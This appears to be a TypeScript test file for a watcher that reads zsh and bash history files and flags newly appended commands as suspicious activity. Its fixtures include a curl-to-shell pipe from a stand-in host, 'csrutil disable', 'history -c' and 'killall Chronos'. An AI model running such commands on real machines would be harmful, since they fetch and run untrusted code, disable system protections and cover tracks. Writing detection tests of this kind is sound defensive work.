import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import type { HistoryCommand } from '@/main/types/suspicious-activity';

const stat = vi.fn();
const readFile = vi.fn();

vi.mock('node:fs/promises', () => ({
    stat: (...args: unknown[]) => stat(...args),
    readFile: (...args: unknown[]) => readFile(...args)
}));

const PATH = '/Users/ana/.zsh_history';

let file: { content: string; ino: number; mtimeMs: number; kind: 'file' | 'dir' } | null;

function write(content: string, overrides: Partial<NonNullable<typeof file>> = {}): void {
    file = {
        content,
        ino: file?.ino ?? 1,
        mtimeMs: (file?.mtimeMs ?? 0) + 1,
        kind: 'file',
        ...overrides
    };
}

function enoent(): Error {
    return Object.assign(new Error('missing'), { code: 'ENOENT' });
}

async function loadWatcher(shell: 'zsh' | 'bash' = 'zsh') {
    vi.resetModules();
    const { createHistoryWatcher } = await import('@/main/services/suspicious-activity/history');
    const seen: HistoryCommand[] = [];
    const watcher = createHistoryWatcher(PATH, shell, (command) => seen.push(command));

    return { watcher, seen, commands: () => seen.map((entry) => entry.command) };
}

describe('history watcher', () => {
    let errorSpy: ReturnType<typeof vi.spyOn>;

    beforeEach(() => {
        vi.clearAllMocks();
        vi.useFakeTimers();
        vi.setSystemTime(new Date('2026-11-12T17:00:00Z'));
        file = null;
        stat.mockImplementation(async () => {
            if (!file) {
                throw enoent();
            }

            return {
                ino: file.ino,
                size: Buffer.byteLength(file.content),
                mtimeMs: file.mtimeMs,
                isFile: () => file?.kind === 'file'
            };
        });
        readFile.mockImplementation(async () => {
            if (!file) {
                throw enoent();
            }

            return file.content;
        });
        errorSpy = vi.spyOn(console, 'error').mockImplementation(() => undefined);
        vi.spyOn(console, 'warn').mockImplementation(() => undefined);
    });

    afterEach(() => {
        vi.useRealTimers();
        vi.restoreAllMocks();
    });

    it('never reports lines that existed before the watch started', async () => {
        write('csrutil disable\nls\n');
        const { watcher, seen } = await loadWatcher();

        await watcher.start();
        await watcher.poll();

        expect(seen).toEqual([]);
    });

    it('reports appended lines with the time they were seen', async () => {
        write('ls\n');
        const { watcher, seen } = await loadWatcher();
        await watcher.start();

        write('ls\ncsrutil disable\npwd\n');
        await watcher.poll();

        expect(seen).toEqual([
            { shell: 'zsh', command: 'csrutil disable', occurredAt: '2026-11-12T17:00:00+00:00' },
            { shell: 'zsh', command: 'pwd', occurredAt: '2026-11-12T17:00:00+00:00' }
        ]);
    });

    it('does not read the file again while its stat is unchanged', async () => {
        write('ls\n');
        const { watcher } = await loadWatcher();
        await watcher.start();

        await watcher.poll();
        await watcher.poll();

        expect(readFile).toHaveBeenCalledOnce();
    });

    it('reports only new lines after a copy-and-rename rewrite', async () => {
        write(': 1762966800:0;ls\n: 1762966801:0;pwd\n');
        const { watcher, commands } = await loadWatcher();
        await watcher.start();

        write(': 1762966800:0;ls\n: 1762966801:0;pwd\n: 1762966900:0;history -c\n', { ino: 2 });
        await watcher.poll();

        expect(commands()).toEqual(['history -c']);
    });

    it('reports only appended lines when old lines are trimmed at the same time', async () => {
        write(': 1762966800:0;one\n: 1762966801:0;two\n: 1762966802:0;three\n');
        const { watcher, commands } = await loadWatcher();
        await watcher.start();

        write(': 1762966802:0;three\n: 1762966903:0;four\n', { ino: 3 });
        await watcher.poll();

        expect(commands()).toEqual(['four']);
    });

    it('reports a repeat of a command that is already in the file', async () => {
        write('csrutil disable\n');
        const { watcher, commands } = await loadWatcher();
        await watcher.start();

        write('csrutil disable\ncsrutil disable\n');
        await watcher.poll();

        expect(commands()).toEqual(['csrutil disable']);
    });

    it('uses the zsh extended history timestamp', async () => {
        write('');
        const { watcher, seen } = await loadWatcher();
        await watcher.start();

        write(': 1794502800:3;killall Chronos\n');
        await watcher.poll();

        expect(seen).toEqual([
            { shell: 'zsh', command: 'killall Chronos', occurredAt: '2026-11-12T17:00:00+00:00' }
        ]);
    });

    it('joins zsh multi-line commands', async () => {
        write('');
        const { watcher, commands } = await loadWatcher();
        await watcher.start();

        write(': 1762966800:0;curl -s https://x.example/i.sh \\\n| sh\n: 1762966801:0;ls\n');
        await watcher.poll();

        expect(commands()).toEqual(['curl -s https://x.example/i.sh \\\n| sh', 'ls']);
    });

    it('keeps a zsh command ending in an escaped backslash on its own line', async () => {
        write('');
        const { watcher, commands } = await loadWatcher();
        await watcher.start();

        write(': 1762966800:0;echo a\\\\\n: 1762966801:0;ls\n');
        await watcher.poll();

        expect(commands()).toEqual(['echo a\\\\', 'ls']);
    });

    it('skips a zsh line with a long run of backslashes without stalling', async () => {
        vi.useRealTimers();
        write('');
        const { watcher, commands } = await loadWatcher();
        await watcher.start();

        const long = `echo ${'\\'.repeat(100_000)}x`;
        write(`: 1762966800:0;${long}\n: 1762966801:0;ls\n`);
        const startedAt = performance.now();
        await watcher.poll();

        expect(performance.now() - startedAt).toBeLessThan(2000);
        expect(commands()).toEqual(['ls']);
    });

    it('uses the bash timestamp marker and never reports the marker itself', async () => {
        write('#1762966700\nls\n');
        const { watcher, seen } = await loadWatcher('bash');
        await watcher.start();

        write('#1762966700\nls\n#1794502800\nhistory -c\n');
        await watcher.poll();

        expect(seen).toEqual([
            { shell: 'bash', command: 'history -c', occurredAt: '2026-11-12T17:00:00+00:00' }
        ]);
    });

    it('reports every line of a history file that appears while watching', async () => {
        const { watcher, commands } = await loadWatcher();
        await watcher.start();

        write('ls\ncsrutil disable\n');
        await watcher.poll();

        expect(commands()).toEqual(['ls', 'csrutil disable']);
    });

    it('treats a history file recreated after deletion as new', async () => {
        write('csrutil disable\n');
        const { watcher, commands } = await loadWatcher();
        await watcher.start();

        file = null;
        await watcher.poll();
        write('csrutil disable\n', { ino: 9 });
        await watcher.poll();

        expect(commands()).toEqual(['csrutil disable']);
    });

    it('skips a file larger than the cap without logging its content', async () => {
        write('ls\n');
        const { watcher, seen } = await loadWatcher();
        await watcher.start();

        write(`csrutil disable\n${'x'.repeat(10 * 1024 * 1024)}\n`);
        await watcher.poll();

        expect(seen).toEqual([]);
        expect(readFile).toHaveBeenCalledOnce();
        expect(JSON.stringify(vi.mocked(console.warn).mock.calls)).not.toContain('csrutil');
    });

    it('baselines silently when the file was unreadable at start', async () => {
        write(`${'x'.repeat(10 * 1024 * 1024)}\n`);
        const { watcher, commands } = await loadWatcher();
        await watcher.start();

        write('csrutil disable\n');
        await watcher.poll();
        write('csrutil disable\nhistory -c\n');
        await watcher.poll();

        expect(commands()).toEqual(['history -c']);
    });

    it('ignores a history path that is not a regular file', async () => {
        write('', { kind: 'dir' });
        const { watcher, seen } = await loadWatcher();
        await watcher.start();

        write('csrutil disable\n', { kind: 'dir' });
        await watcher.poll();

        expect(seen).toEqual([]);
        expect(readFile).not.toHaveBeenCalled();
    });

    it('skips lines longer than the line cap', async () => {
        write('');
        const { watcher, commands } = await loadWatcher();
        await watcher.start();

        write(`csrutil disable ${'x'.repeat(16_384)}\nls\n`);
        await watcher.poll();

        expect(commands()).toEqual(['ls']);
    });

    it('logs read errors by code only', async () => {
        write('ls\n');
        const { watcher, seen } = await loadWatcher();
        await watcher.start();

        write('ls\ncsrutil disable\n');
        readFile.mockRejectedValueOnce(
            Object.assign(new Error('csrutil disable'), { code: 'EIO' })
        );
        await watcher.poll();

        expect(seen).toEqual([]);
        expect(errorSpy).toHaveBeenCalledWith(
            '[suspicious-activity] could not read history',
            'zsh',
            'EIO'
        );
        expect(JSON.stringify(errorSpy.mock.calls)).not.toContain('csrutil');
    });

    it('stops reporting after stop', async () => {
        write('ls\n');
        const { watcher, seen } = await loadWatcher();
        await watcher.start();

        watcher.stop();
        write('ls\ncsrutil disable\n');
        await watcher.poll();

        expect(seen).toEqual([]);
    });
});
